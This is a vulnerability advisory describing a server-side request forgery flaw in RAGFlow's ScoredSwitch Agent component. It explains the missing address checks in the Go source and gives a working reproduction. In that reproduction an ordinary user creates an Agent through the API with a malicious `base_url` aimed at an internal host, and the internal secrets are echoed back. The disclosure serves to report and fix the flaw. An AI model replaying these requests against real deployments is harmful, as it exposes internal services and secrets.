# RAGFlow ScoredSwitch component `base_url` validation bypass leads to server-side SSRF

## Vulnerability Introduction

RAGFlow's ScoredSwitch Agent component reads `base_url` from component parameters and sends a server-side HTTP POST to that address. The code only checks that the URL is `http`/`https` and does not block loopback, private-network, or cloud metadata addresses. A regular authenticated user can create an Agent whose ScoredSwitch component uses an attacker-controlled `base_url`, causing RAGFlow to request internal HTTP services and return the response in the Agent output.

**CWE:** CWE-918 · **CVSS 3.1:** 7.7 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`) · **Affected version:** infiniflow/ragflow @ main / v1.1.0 (ScoredSwitch introduced 2026-11-18; reproduced on 2026-12-27) · **Repository:** https://github.com/infiniflow/ragflow

**Preconditions:** the RAGFlow instance allows user registration or the attacker has a regular account; the authenticated user can create and run their own Agent; the RAGFlow server can reach the target internal HTTP address.

## Vulnerability Analysis

**1. Component parameters accept `base_url` / `api_key`:** the component factory in `internal/agent/component/scored_switch.go:512-557` reads these fields directly from `params`:

```go
if v, ok := stringFrom(params, "api_key"); ok {
    p.APIKey = v
}
if v, ok := stringFrom(params, "base_url"); ok {
    p.BaseURL = v
}
```

The frontend form does not expose `base_url`, but `POST /api/v1/agents` accepts the complete Agent DSL and component `params`; a regular user can create an Agent containing ScoredSwitch with attacker-controlled parameters, and `RunAgent` instantiates the component with them.

![scored_switch.go — component params read base_url / api_key directly](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-baseurl-params.png)

**2. URL validation only checks the scheme:** `internal/agent/component/scored_switch_fields.go:120-135` and `scored_switch_request.go:91-124` only verify that the URL is an absolute `http`/`https` URL:

```go
parsed, err := url.Parse(raw)
if err != nil || parsed.Scheme == "" || parsed.Host == "" {
    return "", &ParamError{Field: "base_url", Reason: "must be an absolute http(s) URL"}
}
if parsed.Scheme != "http" && parsed.Scheme != "https" {
    return "", &ParamError{Field: "base_url", Reason: "must be http or https"}
}
```

There is no DNS resolution/IP-address check, no loopback/RFC1918/link-local/metadata block, and no redirect-hop validation.

![scored_switch_fields.go — only URL scheme is checked, no private/loopback/metadata block](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-endpoint-validation.png)

**3. Direct POST with an HTTP client that has no SSRF protection:** `internal/agent/component/scored_switch_http.go:30-61` uses a global `http.Client{Timeout: 120 * time.Second}` and directly sends a POST to `call.Endpoint`:

```go
req, err := http.NewRequestWithContext(ctx, http.MethodPost, call.Endpoint, bytes.NewReader(call.Body))
...
resp, err := scoringHTTPClient.Do(req)
```

RAGFlow already has SSRF protection in `internal/agent/tool/ssrf.go` (`ResolveAndValidate()` / `DoPinned()`), but the ScoredSwitch component does not reuse it.

![scored_switch_http.go — httpScoringPoster posts directly to call.Endpoint](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-http-code.png)

**4. Response contents enter component output:** `scored_switch.go:170-180` stores the response body in `out["raw"]`, and the subsequent Message node / `workflow_finished` event returns that raw content.

## Vulnerability Reproduction

The full RAGFlow v1.1.0 Docker Compose stack was started (`ragflow-cpu`, Infinity, MySQL, Kvrocks, NATS, MinIO). Web/API is available at `http://127.0.0.1:8686`, and the health endpoint returns:

```json
{"db":"ok","redis":"ok","doc_engine":"ok","storage":"ok","message_queue":"ok","status":"ok"}
```

RAGFlow web frontend login page:

![RAGFlow web frontend](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-webui.png)

### 1. Register an ordinary user

Registered `attacker@example.com` through the real API; the response contains `"is_superuser":false`:

![Ordinary user registration request and full response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-register-api.png)

### 2. Create an Agent with a malicious `base_url`

Using the ordinary user's token, called `POST /api/v1/agents` with an Agent DSL containing a ScoredSwitch component configured with:

```json
{
  "model_id": "attacker-model",
  "driver": "openai",
  "api_key": "sk-attacker",
  "base_url": "http://host.docker.internal:18090/api/v1",
  "query": "hello",
  "request_format": "content_parts",
  "items": [
    {"name": "A", "description": "option A", "uuid": "a", "to": ["Message:poc"]},
    {"name": "B", "description": "option B", "uuid": "b", "to": ["Message:poc"]}
  ]
}
```

Creation succeeded with `code:0` and returned Agent ID `e58fd34438f1427b8cc36a11436def1e`:

![Create Agent request and full response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-create-agent-api.png)

### 3. Local simulated internal target (SSRF verification)

A reproduction HTTP listener was started on the host at `127.0.0.1:18090` (bound to `0.0.0.0`; the container reaches it through the host gateway address `host.docker.internal`, simulating an internal service reachable from the server). It returns:

```json
{"answers":{"route":{"type":"choice","probabilities":{"A":0.9,"B":0.1}}},"internal_only_marker":"RAGFLOW_F1_SSRF_OK","internal_only_secret":"RAGFLOW_F1_INTERNAL_SECRET_7f3a9c2d5e81"}
```

### 4. Run the Agent and trigger server-side SSRF

The ordinary user calls:

```http
POST /api/v1/agents/e58fd34438f1427b8cc36a11436def1e/run HTTP/1.1
Host: 127.0.0.1:8686
Authorization: Bearer <attacker token>
Content-Type: application/json

{"query":"hello"}
```

RAGFlow's ScoredSwitch node sends a POST to `http://host.docker.internal:18090/api/alpha/decisions`. The target log confirms the request comes from the RAGFlow container (`client=172.19.0.7`):

```text
2026-12-27T17:29:03.354866 POST /api/alpha/decisions client=172.19.0.7 Host=host.docker.internal:18090 Auth=Bearer sk-attacker
BODY {"model":"attacker-model","questions":{"route":{"criteria":{"A":"option A","B":"option B"},"instructions":"Which option best matches the case?","type":"choice"}},"state":"hello"}
```

![Local simulated internal target log — POST from RAGFlow container client=172.19.0.7](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-target-log.png)

The Agent SSE response echoes the internal target contents in ScoredSwitch `raw` and in the final `message` / `workflow_finished` outputs:

```text
"internal_only_marker":"RAGFLOW_F1_SSRF_OK"
"internal_only_secret":"RAGFLOW_F1_INTERNAL_SECRET_7f3a9c2d5e81"
```

Complete Run Agent request and SSE response:

![Run Agent request and complete SSE response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-ragflow-f1-run-agent-api.png)
